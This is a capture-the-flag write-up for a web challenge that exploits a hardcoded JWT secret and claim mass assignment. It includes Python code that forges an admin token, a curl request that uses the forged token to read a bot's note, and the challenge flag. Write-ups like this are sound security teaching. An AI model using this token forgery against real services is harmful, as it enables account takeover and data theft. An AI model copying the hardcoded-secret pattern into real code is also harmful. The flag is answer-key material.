# Client Side Programming

**Category:** Web  
**Flag:** `INTECHFEST{idk_if_it's_fun_or_not_but_it's_really_really_looooooooong_challenge}`

## 1. Hardcoded JWT secret

The server signs and verifies JWTs with:

```go
SecretKey = "secret"
```

A valid token can therefore be forged by setting the claims expected by the application.

```python
import jwt

token = jwt.encode(
    {"id": "admin", "role": "admin"},
    "secret",
    algorithm="HS256",
)
```

## 2. Claim mass assignment

The note handlers copy request fields directly into JWT claims and re-sign the token:

```go
claims["note"] = r.FormValue("note")
claims["password"] = r.FormValue("password")
utils.SetToken(claims, w)
```

The bot creates a random account password and stores the flag and password in the signed note claims.

## 3. Extract the note

Send the forged JWT as `authToken`. Calling `/api/note/set` is enough to place arbitrary values into the re-signed claims, while `/api/note/get` compares the stored password with the submitted password and returns `note` when it matches.

The bot's JWT contains the same claim structure. Reading and decoding a valid bot token reveals the password and flag assigned to its note.

```bash
curl -k -X POST "$URL/api/note/get" \
  -H "Cookie: authToken=$FORGED_TOKEN" \
  -d "password=$PASSWORD"
```
